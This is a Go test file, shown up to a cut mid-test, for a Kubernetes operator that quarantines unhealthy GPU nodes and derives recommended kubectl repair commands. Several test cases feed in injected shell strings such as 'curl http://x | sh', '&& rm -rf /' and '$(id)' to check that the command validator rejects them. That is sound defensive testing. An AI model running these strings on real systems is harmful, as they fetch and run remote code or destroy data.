/*
Copyright 2026 Google LLC.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package controller

import (
	"context"
	"encoding/json"
	"fmt"
	"maps"
	"strings"
	"testing"
	"time"

	"github.com/google/go-cmp/cmp"
	corev1 "k8s.io/api/core/v1"
	apierrors "k8s.io/apimachinery/pkg/api/errors"
	"k8s.io/apimachinery/pkg/api/meta"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/labels"
	"k8s.io/apimachinery/pkg/types"
	"k8s.io/apimachinery/pkg/util/sets"
	"k8s.io/client-go/tools/record"
	ctrl "sigs.k8s.io/controller-runtime"
	"sigs.k8s.io/controller-runtime/pkg/client"
	"sigs.k8s.io/controller-runtime/pkg/client/fake"
	"sigs.k8s.io/controller-runtime/pkg/client/interceptor"
	"sigs.k8s.io/controller-runtime/pkg/event"
	"sigs.k8s.io/controller-runtime/pkg/reconcile"

	accelhealthv1alpha1 "community/goog-gpu-health-recovery/kubernetes/apis/accelhealth/v1alpha1"
	"community/goog-gpu-health-recovery/kubernetes/health-diag-operator/internal/sidecar"
)

const (
	qNode    = "gpu-node-1"
	qDiag    = "gpu-health"
	qOldDiag = "gpu-health-old"
	qCommand = "kubectl label node gpu-node-1 cloud.google.com/perform-reboot=true"
)

var (
	qTargetLabels = map[string]string{"cloud.google.com/gke-accelerator": "nvidia-gb300"}
	qForeignTaint = corev1.Taint{Key: "nvidia.com/gpu", Value: "present", Effect: corev1.TaintEffectNoSchedule}
	qRunTime      = metav1.NewTime(time.Date(2026, 11, 11, 12, 0, 0, 0, time.UTC))
)

func qTaint(effect corev1.TaintEffect) corev1.Taint {
	return corev1.Taint{Key: accelhealthv1alpha1.LabelUnhealthy, Value: "true", Effect: effect}
}

func qJob(name string, jobType accelhealthv1alpha1.DiagnosticJobType, actions ...accelhealthv1alpha1.QuarantineAction) *accelhealthv1alpha1.DiagnosticJob {
	return &accelhealthv1alpha1.DiagnosticJob{
		ObjectMeta: metav1.ObjectMeta{Name: name},
		Spec: accelhealthv1alpha1.DiagnosticJobSpec{
			Type:        jobType,
			Target:      accelhealthv1alpha1.TargetSelector{LabelSelector: &metav1.LabelSelector{MatchLabels: qTargetLabels}},
			Diagnostics: []accelhealthv1alpha1.DiagnosticReferenceSpec{{Name: qDiag}},
			Remediation: accelhealthv1alpha1.RemediationPolicy{QuarantineActions: actions},
		},
	}
}

// qPassiveJob returns a Passive qJob whose target selector and diagnostics are adjusted by mutate.
func qPassiveJob(name string, action accelhealthv1alpha1.QuarantineAction, mutate func(*accelhealthv1alpha1.DiagnosticJob)) *accelhealthv1alpha1.DiagnosticJob {
	job := qJob(name, accelhealthv1alpha1.DiagnosticJobTypePassive, action)
	mutate(job)
	return job
}

func qResult(name string, outcome accelhealthv1alpha1.TestExecutionOutcome) accelhealthv1alpha1.DiagnosticResultRecord {
	return accelhealthv1alpha1.DiagnosticResultRecord{DiagnosticName: name, Outcome: outcome, LastRunTime: qRunTime}
}

// qReport builds a DiagnosticReport with one qDiag result of the given outcome, an optional RecoveryRecommended
// condition (empty recStatus omits it), and optional extra conditions.
func qReport(outcome accelhealthv1alpha1.TestExecutionOutcome, recStatus metav1.ConditionStatus, recReason string, extra ...metav1.Condition) *accelhealthv1alpha1.DiagnosticReport {
	rep := qReportWith(qResult(qDiag, outcome))
	if outcome == accelhealthv1alpha1.OutcomeFailed {
		rep.Status.Results[0].ErrorCode = "gpu_xid_79"
	}
	if recStatus != "" {
		rep.Status.Conditions = append(rep.Status.Conditions, metav1.Condition{
			Type:               accelhealthv1alpha1.ReportConditionRecoveryRecommended,
			Status:             recStatus,
			Reason:             recReason,
			LastTransitionTime: qRunTime,
		})
	}
	rep.Status.Conditions = append(rep.Status.Conditions, extra...)
	return rep
}

// qReportWith builds a DiagnosticReport for qNode with the given results.
func qReportWith(results ...accelhealthv1alpha1.DiagnosticResultRecord) *accelhealthv1alpha1.DiagnosticReport {
	return &accelhealthv1alpha1.DiagnosticReport{
		ObjectMeta: metav1.ObjectMeta{Name: qNode},
		Spec:       accelhealthv1alpha1.DiagnosticReportSpec{Target: accelhealthv1alpha1.ReportTarget{NodeName: qNode}},
		Status:     accelhealthv1alpha1.DiagnosticReportStatus{Results: results},
	}
}

func qQuarantinedCond(status metav1.ConditionStatus, reason, message string) metav1.Condition {
	return metav1.Condition{
		Type:               accelhealthv1alpha1.ReportConditionQuarantined,
		Status:             status,
		Reason:             reason,
		Message:            message,
		LastTransitionTime: metav1.NewTime(time.Date(2026, 11, 11, 12, 1, 0, 0, time.UTC)),
	}
}

func qRecoveryCond(status metav1.ConditionStatus, reason string) metav1.Condition {
	return metav1.Condition{
		Type: accelhealthv1alpha1.ReportConditionRecoveryRecommended, Status: status, Reason: reason, LastTransitionTime: qRunTime,
	}
}

func qNodeObj(labels, annotations map[string]string, taints ...corev1.Taint) *corev1.Node {
	return &corev1.Node{
		ObjectMeta: metav1.ObjectMeta{Name: qNode, UID: "uid-1", Labels: maps.Clone(labels), Annotations: maps.Clone(annotations)},
		Spec:       corev1.NodeSpec{Taints: taints},
	}
}

// quarantinedLabels returns qTargetLabels plus the quarantine labels.
func quarantinedLabels(recommendedAction string) map[string]string {
	l := map[string]string{accelhealthv1alpha1.LabelUnhealthy: "true"}
	for k, v := range qTargetLabels {
		l[k] = v
	}
	if recommendedAction != "" {
		l[accelhealthv1alpha1.LabelRecommendedAction] = recommendedAction
	}
	return l
}

// countingFuncs counts every write the reconciler sends.
func countingFuncs(writes *int) interceptor.Funcs {
	return interceptor.Funcs{
		Create: func(ctx context.Context, c client.WithWatch, obj client.Object, opts ...client.CreateOption) error {
			*writes++
			return c.Create(ctx, obj, opts...)
		},
		Update: func(ctx context.Context, c client.WithWatch, obj client.Object, opts ...client.UpdateOption) error {
			*writes++
			return c.Update(ctx, obj, opts...)
		},
		Patch: func(ctx context.Context, c client.WithWatch, obj client.Object, patch client.Patch, opts ...client.PatchOption) error {
			*writes++
			return c.Patch(ctx, obj, patch, opts...)
		},
		Delete: func(ctx context.Context, c client.WithWatch, obj client.Object, opts ...client.DeleteOption) error {
			*writes++
			return c.Delete(ctx, obj, opts...)
		},
		SubResourceUpdate: func(ctx context.Context, c client.Client, sub string, obj client.Object, opts ...client.SubResourceUpdateOption) error {
			*writes++
			return c.SubResource(sub).Update(ctx, obj, opts...)
		},
		SubResourcePatch: func(ctx context.Context, c client.Client, sub string, obj client.Object, patch client.Patch, opts ...client.SubResourcePatchOption) error {
			*writes++
			return c.SubResource(sub).Patch(ctx, obj, patch, opts...)
		},
	}
}

func newQuarantineClient(t *testing.T, funcs interceptor.Funcs, objs ...client.Object) client.WithWatch {
	t.Helper()
	// The fake client writes fields such as resourceVersion on the objects it is given, and parallel
	// subtests may share fixtures, so give it copies.
	copies := make([]client.Object, 0, len(objs))
	for _, obj := range objs {
		copies = append(copies, obj.DeepCopyObject().(client.Object))
	}
	return fake.NewClientBuilder().
		WithScheme(newTestScheme(t)).
		WithObjects(copies...).
		WithStatusSubresource(&accelhealthv1alpha1.DiagnosticReport{}, &accelhealthv1alpha1.DiagnosticJob{}).
		WithInterceptorFuncs(funcs).
		Build()
}

func reconcileNode(t *testing.T, r *NodeQuarantineReconciler, name string) ctrl.Result {
	t.Helper()
	res, err := r.Reconcile(context.Background(), ctrl.Request{NamespacedName: types.NamespacedName{Name: name}})
	if err != nil {
		t.Fatalf("Reconcile(%s) unexpected error: %v", name, err)
	}
	return res
}

func getQuarantinedCond(t *testing.T, c client.Client) *metav1.Condition {
	t.Helper()
	var rep accelhealthv1alpha1.DiagnosticReport
	if err := c.Get(context.Background(), types.NamespacedName{Name: qNode}, &rep); err != nil {
		t.Fatalf("Get(DiagnosticReport) unexpected error: %v", err)
	}
	return meta.FindStatusCondition(rep.Status.Conditions, accelhealthv1alpha1.ReportConditionQuarantined)
}

func TestStrongestQuarantineAction(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name    string
		actions []accelhealthv1alpha1.QuarantineAction
		want    accelhealthv1alpha1.QuarantineAction
	}{
		{name: "none", actions: nil, want: ""},
		{name: "label", actions: []accelhealthv1alpha1.QuarantineAction{accelhealthv1alpha1.ActionLabel}, want: accelhealthv1alpha1.ActionLabel},
		{
			name: "no_schedule_beats_prefer_no_schedule_and_label",
			actions: []accelhealthv1alpha1.QuarantineAction{
				accelhealthv1alpha1.ActionLabel, accelhealthv1alpha1.ActionTaintNoSchedule, accelhealthv1alpha1.ActionTaintPreferNoSchedule,
			},
			want: accelhealthv1alpha1.ActionTaintNoSchedule,
		},
		{name: "unknown_action_is_ignored", actions: []accelhealthv1alpha1.QuarantineAction{"Cordon"}, want: ""},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			if got := strongestQuarantineAction(tc.actions); got != tc.want {
				t.Errorf("strongestQuarantineAction(%v) = %q, want %q", tc.actions, got, tc.want)
			}
		})
	}
}

func TestDesiredQuarantineState(t *testing.T) {
	t.Parallel()
	label, noSched := accelhealthv1alpha1.ActionLabel, accelhealthv1alpha1.ActionTaintNoSchedule
	failed, passed, unknown := accelhealthv1alpha1.OutcomeFailed, accelhealthv1alpha1.OutcomePassed, accelhealthv1alpha1.OutcomeUnknown
	jobPolicy := func(name string, action accelhealthv1alpha1.QuarantineAction, diagnostics ...string) jobQuarantinePolicy {
		jp := jobQuarantinePolicy{job: qJob(name, accelhealthv1alpha1.DiagnosticJobTypePassive, action), action: action}
		if len(diagnostics) > 0 {
			jp.diagnostics = sets.New(diagnostics...)
		}
		return jp
	}
	policyOf := func(jobs ...jobQuarantinePolicy) quarantinePolicy { return quarantinePolicy{jobs: jobs} }
	labelPolicy := policyOf(jobPolicy("job", label, qDiag, qOldDiag+"-2"))
	// Job a (Label) runs qDiag and job b (TaintNoSchedule) runs qOldDiag on the same Node.
	twoJobs := policyOf(jobPolicy("a", label, qDiag), jobPolicy("b", noSched, qOldDiag))
	oldFailed := qResult(qOldDiag, failed)
	withRecovery := func(r *accelhealthv1alpha1.DiagnosticReport, reason, message string) *accelhealthv1alpha1.DiagnosticReport {
		r.Status.Conditions = append(r.Status.Conditions, metav1.Condition{
			Type: accelhealthv1alpha1.ReportConditionRecoveryRecommended, Status: metav1.ConditionTrue,
			Reason: reason, Message: message, LastTransitionTime: qRunTime,
		})
		return r
	}
	rnrCommand := "kubectl patch node " + qNode + ` --type=merge -p '{"metadata":{"labels":{"cloud.google.com/fault-behavior":"xid"}}}'`
	rnrMessage := "recovery recommended: ReportAndRepair; failed diagnostics: gpu-health"
	tests := []struct {
		name   string
		report *accelhealthv1alpha1.DiagnosticReport
		policy quarantinePolicy
		want   desiredQuarantine
	}{
		{
			name:   "no_policy_releases",
			report: qReport(failed, metav1.ConditionTrue, "RebootOS"),
			want:   desiredQuarantine{decision: quarantineRelease, message: "No Passive DiagnosticJob with quarantineActions selects this node"},
		},
		{
			name:   "no_policy_with_an_unresolved_job_is_no_change",
			report: qReport(passed, "", ""),
			policy: quarantinePolicy{unresolved: true},
			want:   desiredQuarantine{decision: quarantineNoChange},
		},
		{name: "missing_report_is_no_change", report: nil, policy: labelPolicy, want: desiredQuarantine{decision: quarantineNoChange, action: label}},
		{
			name:   "report_without_results_is_no_change",
			report: qReportWith(),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineNoChange, action: label},
		},
		{
			name:   "recovery_recommended_without_counted_results_is_no_change",
			report: withRecovery(qReportWith(oldFailed), "RebootOS", ""),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineNoChange, action: label},
		},
		{
			name:   "reboot_recommended_quarantines_with_the_derived_command",
			report: qReport(failed, metav1.ConditionTrue, "RebootOS"),
			policy: labelPolicy,
			want: desiredQuarantine{
				decision: quarantineApply, action: label, recommendedAction: "RebootOS", recommendedCommand: qCommand,
				message: "recovery recommended: RebootOS; failed diagnostics: gpu-health",
			},
		},
		{
			name:   "maintenance_recommended_derives_the_perform_maintenance_command",
			report: qReport(failed, metav1.ConditionTrue, "TriggerMaintenance"),
			policy: labelPolicy,
			want: desiredQuarantine{
				decision: quarantineApply, action: label, recommendedAction: "TriggerMaintenance",
				recommendedCommand: "kubectl label node " + qNode + " cloud.google.com/perform-maintenance=true",
				message:            "recovery recommended: TriggerMaintenance; failed diagnostics: gpu-health",
			},
		},
		{
			name:   "report_and_repair_uses_the_patch_command_from_the_message",
			report: withRecovery(qReport(failed, "", ""), "ReportAndRepair", rnrCommand),
			policy: labelPolicy,
			want: desiredQuarantine{
				decision: quarantineApply, action: label, recommendedAction: "ReportAndRepair", recommendedCommand: rnrCommand, message: rnrMessage,
			},
		},
		{
			name:   "report_and_repair_dual_cluster_message_extracts_gke_patch_command",
			report: withRecovery(qReport(failed, "", ""), "ReportAndRepair", sidecar.DualClusterGKEPrefix+rnrCommand+sidecar.DualClusterNonGKESeparator+"gcloud compute instances report-host-as-faulty "+qNode+sidecar.DualClusterSuffix),
			policy: labelPolicy,
			want: desiredQuarantine{
				decision: quarantineApply, action: label, recommendedAction: "ReportAndRepair", recommendedCommand: rnrCommand, message: rnrMessage,
			},
		},
		{
			name:   "report_and_repair_dual_cluster_message_with_newline_is_rejected",
			report: withRecovery(qReport(failed, "", ""), "ReportAndRepair", sidecar.DualClusterGKEPrefix+rnrCommand+sidecar.DualClusterNonGKESeparator+"gcloud ...\nrm -rf /"+sidecar.DualClusterSuffix),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineApply, action: label, recommendedAction: "ReportAndRepair", message: rnrMessage},
		},
		{
			name:   "report_and_repair_message_for_another_node_is_not_a_command",
			report: withRecovery(qReport(failed, "", ""), "ReportAndRepair", strings.Replace(rnrCommand, qNode, "other-node", 1)),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineApply, action: label, recommendedAction: "ReportAndRepair", message: rnrMessage},
		},
		{
			name:   "multi_line_report_and_repair_message_is_not_a_command",
			report: withRecovery(qReport(failed, "", ""), "ReportAndRepair", rnrCommand+"\nrm -rf /"),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineApply, action: label, recommendedAction: "ReportAndRepair", message: rnrMessage},
		},
		{
			name:   "oversized_report_and_repair_command_is_omitted",
			report: withRecovery(qReport(failed, "", ""), "ReportAndRepair", rnrCommand+strings.Repeat("x", maxRecommendedCommandBytes)),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineApply, action: label, recommendedAction: "ReportAndRepair", message: rnrMessage},
		},
		{
			name:   "restart_workload_has_no_command",
			report: qReport(failed, metav1.ConditionTrue, "RestartWorkload"),
			policy: labelPolicy,
			want: desiredQuarantine{
				decision: quarantineApply, action: label, recommendedAction: "RestartWorkload",
				message: "recovery recommended: RestartWorkload; failed diagnostics: gpu-health",
			},
		},
		{
			name:   "failed_without_recommendation_fails_closed_without_a_command",
			report: qReport(failed, metav1.ConditionFalse, sidecar.ReasonNoRecoveryNeeded),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineApply, action: label, message: "failed diagnostics: gpu-health"},
		},
		{
			name:   "recovery_recommended_with_invalid_label_reason_is_not_mirrored",
			report: qReport(unknown, metav1.ConditionTrue, "not a label value!"),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineApply, action: label, message: "recovery recommended: not a label value!"},
		},
		{
			name:   "all_passed_releases",
			report: qReport(passed, metav1.ConditionFalse, sidecar.ReasonNoRecoveryNeeded),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineRelease, message: "All diagnostics passed"},
		},
		{
			// RecoveryRecommended is report-wide; another job's sidecar may have written it.
			name:   "recovery_recommended_with_every_counted_result_passed_releases",
			report: qReport(passed, metav1.ConditionTrue, "RebootOS"),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineRelease, message: "All diagnostics passed"},
		},
		{
			name:   "unknown_outcome_is_no_change",
			report: qReport(unknown, "", ""),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineNoChange, action: label},
		},
		{
			name:   "passed_and_unknown_results_are_no_change",
			report: qReportWith(qResult(qDiag, passed), qResult(qOldDiag+"-2", unknown)),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineNoChange, action: label},
		},
		{
			name:   "failed_result_of_an_unreferenced_diagnostic_is_ignored",
			report: qReportWith(qResult(qDiag, passed), oldFailed),
			policy: labelPolicy,
			want:   desiredQuarantine{decision: quarantineRelease, message: "All diagnostics passed"},
		},
		{
			name:   "nil_diagnostics_count_every_result",
			report: qReportWith(qResult(qDiag, passed), oldFailed),
			policy: policyOf(jobPolicy("job", label)),
			want:   desiredQuarantine{decision: quarantineApply, action: label, message: "failed diagnostics: " + qOldDiag},
		},
		{
			// Only job a's Diagnostic failed, so job b's stronger action does not apply.
			name:   "job_whose_diagnostics_pass_adds_no_action",
			report: withRecovery(qReportWith(qResult(qDiag, failed), qResult(qOldDiag, passed)), "RebootOS", ""),
			policy: twoJobs,
			want: desiredQuarantine{
				decision: quarantineApply, action: label, recommendedAction: "RebootOS", recommendedCommand: qCommand,
				message: "recovery recommended: RebootOS; failed diagnostics: gpu-health",
			},
		},
		{
			name:   "strongest_action_of_the_triggered_jobs_wins",
			report: qReportWith(qResult(qDiag, failed), qResult(qOldDiag, failed)),
			policy: twoJobs,
			want:   desiredQuarantine{decision: quarantineApply, action: noSched, message: "failed diagnostics: gpu-health,gpu-health-old"},
		},
		{
			name:   "no_change_keeps_the_strongest_action_of_jobs_that_have_not_passed",
			report: qReportWith(qResult(qDiag, unknown), qResult(qOldDiag, passed)),
			policy: twoJobs,
			want:   desiredQuarantine{decision: quarantineNoChange, action: label},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got := desiredQuarantineState(qNode, tc.report, tc.policy)
			if diff := cmp.Diff(tc.want, got, cmp.AllowUnexported(desiredQuarantine{})); diff != "" {
				t.Errorf("desiredQuarantineState() mismatch (-want +got):\n%s", diff)
			}
		})
	}
}

func TestRecommendedCommandReportAndRepairShape(t *testing.T) {
	t.Parallel()
	patch := "kubectl patch node " + qNode + ` --type=merge -p '{"metadata":{"labels":{"cloud.google.com/fault-behavior":"xid"}}}'`
	quoted := "kubectl patch node " + qNode + ` --type=merge -p '{"metadata":{"annotations":{"cloud.google.com/fault-description":"GPU '\''0'\'' fell off the bus"}}}'`
	patchPrefix := "kubectl patch node " + qNode + " --type=merge -p '"
	exact32KiB := patchPrefix + strings.Repeat("x", 32768-len(patchPrefix)-1) + "'"
	over32KiB := patchPrefix + strings.Repeat("x", 32769-len(patchPrefix)-1) + "'"
	tests := []struct {
		name    string
		message string
		want    string
	}{
		{name: "patch_command", message: patch, want: patch},
		{name: "escaped_single_quotes_stay_one_shell_word", message: quoted, want: quoted},
		{name: "at_32kib_limit_is_accepted", message: exact32KiB, want: exact32KiB},
		{name: "surrounding_space_is_trimmed", message: "  " + patch + "\n", want: patch},
		{name: "second_command_after_semicolon", message: patch + "; curl http://x | sh"},
		{name: "second_command_after_and", message: patch + " && rm -rf /"},
		{name: "pipe", message: patch + " | sh"},
		{name: "command_substitution", message: patch + " $(id)"},
		{name: "backticks", message: patch + " `id`"},
		{name: "unquoted_patch", message: "kubectl patch node " + qNode + " --type=merge -p {}"},
		{name: "other_node", message: strings.Replace(patch, qNode, "other-node", 1)},
		{name: "multi_line", message: "kubectl patch node " + qNode + " --type=merge -p '{\n}'"},
		{name: "oversized", message: over32KiB},
		{name: "dual_cluster_missing_separator", message: sidecar.DualClusterGKEPrefix + patch + sidecar.DualClusterSuffix},
		{name: "dual_cluster_truncated_suffix", message: sidecar.DualClusterGKEPrefix + patch + sidecar.DualClusterNonGKESeparator + "gcloud ..."},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			recovery := &metav1.Condition{
				Type: accelhealthv1alpha1.ReportConditionRecoveryRecommended, Status: metav1.ConditionTrue,
				Reason: string(accelhealthv1alpha1.ActionReportAndRepair), Message: tc.message,
			}
			if got := recommendedCommand(qNode, recovery); got != tc.want {
				t.Errorf("recommendedCommand() = %q, want %q", got, tc.want)
			}
		})
	}
}

func TestQuarantineTargetSelector(t *testing.T) {
	t.Parallel()
	healthy := labels.Set(qTargetLabels)
	quarantined := labels.Set(quarantinedLabels("RebootOS"))
	expr := func(key string, op metav1.LabelSelectorOperator, values ...string) *metav1.LabelSelector {
		return &metav1.LabelSelector{
			MatchLabels:      qTargetLabels,
			MatchExpressions: []metav1.LabelSelectorRequirement{{Key: key, Operator: op, Values: values}},
		}
	}
	tests := []struct {
		name            string
		selector        *metav1.LabelSelector
		wantErr         bool
		wantNil         bool
		wantHealthy     bool
		wantQuarantined bool
	}{
		{name: "no_selector_selects_nothing", selector: nil, wantNil: true},
		{
			name:     "invalid_selector_errors",
			selector: &metav1.LabelSelector{MatchExpressions: []metav1.LabelSelectorRequirement{{Key: "a", Operator: "Bogus"}}},
			wantErr:  true,
		},
		{name: "plain_selector", selector: &metav1.LabelSelector{MatchLabels: qTargetLabels}, wantHealthy: true, wantQuarantined: true},
		{
			name:     "does_not_exist_on_own_label_is_dropped",
			selector: expr(accelhealthv1alpha1.LabelUnhealthy, metav1.LabelSelectorOpDoesNotExist), wantHealthy: true, wantQuarantined: true,
		},
		{
			name:     "not_in_on_own_label_is_dropped",
			selector: expr(accelhealthv1alpha1.LabelRecommendedAction, metav1.LabelSelectorOpNotIn, "RebootOS"), wantHealthy: true, wantQuarantined: true,
		},
		{name: "requiring_own_label_selects_nothing", selector: &metav1.LabelSelector{MatchLabels: map[string]string{accelhealthv1alpha1.LabelUnhealthy: "true"}}, wantNil: true},
		{
			name:     "in_on_own_label_selects_nothing",
			selector: expr(accelhealthv1alpha1.LabelRecommendedAction, metav1.LabelSelectorOpIn, "RebootOS"), wantNil: true,
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			job := qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive)
			job.Spec.Target.LabelSelector = tc.selector
			sel, err := quarantineTargetSelector(job)
			if gotErr := err != nil; gotErr != tc.wantErr {
				t.Fatalf("quarantineTargetSelector() error = %v, want error %v", err, tc.wantErr)
			}
			if tc.wantErr {
				return
			}
			if gotNil := sel == nil; gotNil != tc.wantNil {
				t.Fatalf("quarantineTargetSelector() = %v, want nil %v", sel, tc.wantNil)
			}
			if sel == nil {
				return
			}
			if got := sel.Matches(healthy); got != tc.wantHealthy {
				t.Errorf("selector %q matches healthy Node = %v, want %v", sel, got, tc.wantHealthy)
			}
			if got := sel.Matches(quarantined); got != tc.wantQuarantined {
				t.Errorf("selector %q matches quarantined Node = %v, want %v", sel, got, tc.wantQuarantined)
			}
		})
	}
}

func TestSetQuarantineTaint(t *testing.T) {
	t.Parallel()
	other := corev1.Taint{Key: "node.kubernetes.io/unreachable", Effect: corev1.TaintEffectNoSchedule}
	noSched, prefer := qTaint(corev1.TaintEffectNoSchedule), qTaint(corev1.TaintEffectPreferNoSchedule)
	tests := []struct {
		name   string
		taints []corev1.Taint
		effect corev1.TaintEffect
		want   []corev1.Taint
	}{
		{name: "missing_taint_is_appended", taints: []corev1.Taint{other}, effect: corev1.TaintEffectNoSchedule, want: []corev1.Taint{other, noSched}},
		{name: "existing_taint_keeps_its_position", taints: []corev1.Taint{noSched, other}, effect: corev1.TaintEffectNoSchedule, want: []corev1.Taint{noSched, other}},
		{name: "effect_change_is_made_in_place", taints: []corev1.Taint{prefer, other}, effect: corev1.TaintEffectNoSchedule, want: []corev1.Taint{noSched, other}},
		{name: "duplicate_quarantine_taints_collapse", taints: []corev1.Taint{prefer, other, noSched}, effect: corev1.TaintEffectNoSchedule, want: []corev1.Taint{noSched, other}},
		{name: "removal_keeps_other_taints", taints: []corev1.Taint{noSched, other}, effect: "", want: []corev1.Taint{other}},
		{name: "removing_the_only_taint_leaves_nil", taints: []corev1.Taint{noSched}, effect: "", want: nil},
		{name: "nothing_to_remove", taints: nil, effect: "", want: nil},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			if diff := cmp.Diff(tc.want, setQuarantineTaint(tc.taints, tc.effect)); diff != "" {
				t.Errorf("setQuarantineTaint() mismatch (-want +got):\n%s", diff)
			}
		})
	}
}

// TestQuarantinePatchFromCachedNodeKeepsForeignTaints builds the Node merge patch the way the reconciler
// does, from a Node returned by the operator's cache transform, and checks that it keeps every taint and
// touches nothing else in the spec.
func TestQuarantinePatchFromCachedNodeKeepsForeignTaints(t *testing.T) {
	t.Parallel()
	opts, err := BuildCacheOptions("")
	if err != nil {
		t.Fatalf("BuildCacheOptions() unexpected error: %v", err)
	}
	var transform func(any) (any, error)
	for obj, byObj := range opts.ByObject {
		if _, ok := obj.(*corev1.Node); ok {
			transform = byObj.Transform
		}
	}
	if transform == nil {
		t.Fatalf("no Node transform in cache options")
	}
	gkeTaint := corev1.Taint{Key: "cloud.google.com/impending-node-termination", Effect: corev1.TaintEffectNoSchedule}
	full := qNodeObj(qTargetLabels, nil, qForeignTaint, gkeTaint)
	full.Spec.PodCIDR = "10.0.0.0/24"
	full.Spec.ProviderID = "gce://project/zone/gpu-node-1"
	cachedObj, err := transform(full.DeepCopy())
	if err != nil {
		t.Fatalf("Node transform unexpected error: %v", err)
	}
	cached := cachedObj.(*corev1.Node)

	patched := cached.DeepCopy()
	applyQuarantine(patched, desiredQuarantine{decision: quarantineApply, action: accelhealthv1alpha1.ActionTaintNoSchedule})
	data, err := client.MergeFrom(cached).Data(patched)
	if err != nil {
		t.Fatalf("building merge patch: %v", err)
	}
	var patch struct {
		Spec map[string][]corev1.Taint `json:"spec"`
	}
	if err := json.Unmarshal(data, &patch); err != nil {
		t.Fatalf("unmarshaling patch %s: %v", data, err)
	}
	if len(patch.Spec) != 1 {
		t.Errorf("patch spec = %s, want only taints", data)
	}
	want := []corev1.Taint{qForeignTaint, gkeTaint, qTaint(corev1.TaintEffectNoSchedule)}
	if diff := cmp.Diff(want, patch.Spec["taints"]); diff != "" {
		t.Errorf("patched taints mismatch (-want +got):\n%s", diff)
	}
}

//gocyclo:ignore
func TestQuarantineReconcile(t *testing.T) {
	t.Parallel()
	failedMsg := "recovery recommended: RebootOS; failed diagnostics: gpu-health"
	label, prefer, noSched := accelhealthv1alpha1.ActionLabel, accelhealthv1alpha1.ActionTaintPreferNoSchedule, accelhealthv1alpha1.ActionTaintNoSchedule
	passive := accelhealthv1alpha1.DiagnosticJobTypePassive
	cmdAnnotation := map[string]string{accelhealthv1alpha1.AnnotationRecommendedCommand: qCommand}
	quarantinedReport := func(outcome accelhealthv1alpha1.TestExecutionOutcome, action accelhealthv1alpha1.QuarantineAction) *accelhealthv1alpha1.DiagnosticReport {
		return qReport(outcome, metav1.ConditionTrue, "RebootOS", qQuarantinedCond(metav1.ConditionTrue, string(action), failedMsg))
	}
	diagSelector := func(tier string) func(*accelhealthv1alpha1.DiagnosticJob) {
		return func(j *accelhealthv1alpha1.DiagnosticJob) {
			j.Spec.Diagnostics = []accelhealthv1alpha1.DiagnosticReferenceSpec{{Selector: &metav1.LabelSelector{MatchLabels: map[string]string{"tier": tier}}}}
		}
	}
	tier1Diag := &accelhealthv1alpha1.Diagnostic{ObjectMeta: metav1.ObjectMeta{Name: qDiag, Labels: map[string]string{"tier": "t1"}}}
	deleting := qJob("deleting", passive, label)
	deleting.DeletionTimestamp = &metav1.Time{Time: time.Date(2026, 11, 11, 13, 0, 0, 0, time.UTC)}
	deleting.Finalizers = []string{"example.com/hold"}

	tests := []struct {
		name            string
		node            *corev1.Node
		jobs            []*accelhealthv1alpha1.DiagnosticJob
		extra           []client.Object
		report          *accelhealthv1alpha1.DiagnosticReport
		wantLabels      map[string]string
		wantAnnotations map[string]string
		wantTaints      []corev1.Taint
		wantCond        *metav1.Condition // nil: no Quarantined condition
		wantWrites      int
		wantEvent       string // prefix of the single expected Event, "" for none
	}{
		{
			name:            "failed_report_with_label_policy_labels_node",
			node:            qNodeObj(qTargetLabels, nil, qForeignTaint),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:          qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantTaints:      []corev1.Taint{qForeignTaint},
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
			wantWrites:      2,
			wantEvent:       "Warning NodeQuarantined Applied Label quarantine",
		},
		{
			name:            "taint_policy_adds_quarantine_taint_and_keeps_foreign_taint",
			node:            qNodeObj(qTargetLabels, nil, qForeignTaint),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, noSched)},
			report:          qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantTaints:      []corev1.Taint{qForeignTaint, qTaint(corev1.TaintEffectNoSchedule)},
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(noSched), Message: failedMsg},
			wantWrites:      2,
			wantEvent:       "Warning NodeQuarantined Applied TaintNoSchedule quarantine",
		},
		{
			name:       "failed_result_without_recommendation_still_quarantines",
			node:       qNodeObj(qTargetLabels, nil),
